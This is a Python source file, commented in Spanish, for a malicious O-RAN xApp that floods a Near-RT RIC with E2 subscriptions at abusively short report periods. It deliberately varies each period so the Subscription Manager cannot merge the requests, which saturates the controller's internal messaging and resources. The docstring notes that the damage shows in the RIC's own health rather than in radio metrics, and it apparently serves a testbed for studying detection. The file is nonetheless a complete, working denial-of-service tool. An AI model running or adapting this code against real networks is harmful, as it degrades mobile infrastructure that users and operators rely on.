#!/usr/bin/env python3
"""
xApp maliciosa: abuso de la plataforma del Near-RT RIC.

Una xApp legitima se suscribe una vez a las metricas de la DU con un periodo de
informe razonable (1 s). Esta, en cambio, abusa de la plataforma: crea una
avalancha de suscripciones E2 con periodos de informe abusivamente cortos. Con
eso satura la mensajeria interna del RIC (submgr, e2term, rtmgr) y dispara el
consumo de recursos del controlador, sin tocar para nada la radio.

Cada suscripcion usa un periodo distinto (periodo base + i*paso). Es deliberado:
el Subscription Manager fusiona las suscripciones identicas de un mismo xApp en
una sola suscripcion E2, asi que peticiones repetidas no cargan la plataforma.
Al variar el periodo, cada peticion es una suscripcion E2 diferente, con su
propio temporizador de informe y su propio flujo de indicaciones. La carga sobre
e2term y submgr crece entonces con el numero de suscripciones.

El dano no aparece en las metricas de radio (el caudal de los terminales sigue
igual), sino en la salud del propio RIC: CPU, memoria y ritmo de mensajeria de
sus contenedores. Por eso la deteccion de este ataque exige vigilar el
controlador, no el RAN.

Reutiliza el mismo SDK (xAppBase, e2sm_kpm) que la xApp de recoleccion, para que
el montaje sea identico al legitimo salvo en el comportamiento.

Uso:
    ./xapp_malicioso.py --e2_node_id=<id> --num_subs=20 --period_ms=10 --period_step_ms=5 --duration=60
"""

import argparse
import signal
import sys
import time

from lib.xAppBase import xAppBase


class XappMalicioso(xAppBase):
    def __init__(self, config, http_server_port, rmr_port, num_subs, period_ms, period_step_ms, duration):
        super(XappMalicioso, self).__init__(config, http_server_port, rmr_port)
        self.num_subs = num_subs
        self.period_ms = period_ms
        self.period_step_ms = period_step_ms
        self.duration = duration
        self.n_ind = 0
        self.n_subs = 0

    def callback(self, *args):
        # Solo contamos: el objetivo es generar carga, no recoger nada.
        self.n_ind += 1
        if self.n_ind % 200 == 0:
            print("  indicaciones recibidas: {}".format(self.n_ind), flush=True)

    @xAppBase.start_function
    def start(self, e2_node_id, ue_ids, metric_names):
        cb = lambda a, s, h, m: self.callback()
        print("Lanzando avalancha: {} suscripciones, periodo base {} ms, paso {} ms".format(
            self.num_subs, self.period_ms, self.period_step_ms), flush=True)
        for i in range(self.num_subs):
            periodo = self.period_ms + i * self.period_step_ms
            try:
                self.e2sm_kpm.subscribe_report_service_style_5(
                    e2_node_id, periodo, ue_ids, metric_names,
                    periodo, cb)
                self.n_subs += 1
            except Exception as e:
                print("  suscripcion {} (periodo {} ms) fallo: {}".format(i, periodo, e), file=sys.stderr, flush=True)
            time.sleep(0.05)
        print("Suscripciones aceptadas: {}/{}".format(self.n_subs, self.num_subs), flush=True)
        print("Manteniendo la carga {} s...".format(self.duration), flush=True)


if __name__ == '__main__':
    ap = argparse.ArgumentParser(description='xApp maliciosa (avalancha de suscripciones)')
    ap.add_argument("--config", type=str, default='')
    ap.add_argument("--http_server_port", type=int, default=8092)
    ap.add_argument("--rmr_port", type=int, default=4562)
    ap.add_argument("--e2_node_id", type=str, default='gnbd_999_070_00019b_0')
    ap.add_argument("--ran_func_id", type=int, default=2)
    ap.add_argument("--ue_ids", type=str, default='0,1,2')
    ap.add_argument("--metrics", type=str, default='DRB.UEThpDl,DRB.UEThpUl,DRB.RlcSduDelayDl')
    ap.add_argument("--num_subs", type=int, default=20, help="numero de suscripciones a crear")
    ap.add_argument("--period_ms", type=int, default=10, help="periodo base de informe (ms); corto = abusivo")
    ap.add_argument("--period_step_ms", type=int, default=5, help="incremento de periodo por suscripcion (ms); evita que el RIC las fusione")
    ap.add_argument("--duration", type=int, default=60, help="segundos que se mantiene el ataque")
    args = ap.parse_args()

    metricas = [m.strip() for m in args.metrics.split(",") if m.strip()]
    ue_ids = [int(x.strip()) for x in args.ue_ids.split(",") if x.strip()]

    xapp = XappMalicioso(args.config, args.http_server_port, args.rmr_port,
                         args.num_subs, args.period_ms, args.period_step_ms, args.duration)
    xapp.e2sm_kpm.set_ran_func_id(args.ran_func_id)

    # Parada robusta por tiempo: SIGALRM a los 'duration' s, pase lo que pase
    # con las indicaciones (si fallan, el ataque igual termina solo).
    def parar(sig, frame):
        xapp.signal_handler(signal.SIGTERM, frame)
    signal.signal(signal.SIGALRM, parar)
    signal.signal(signal.SIGTERM, parar)
    signal.signal(signal.SIGINT, parar)
    signal.alarm(args.duration + 5)

    xapp.start(args.e2_node_id, ue_ids, metricas)
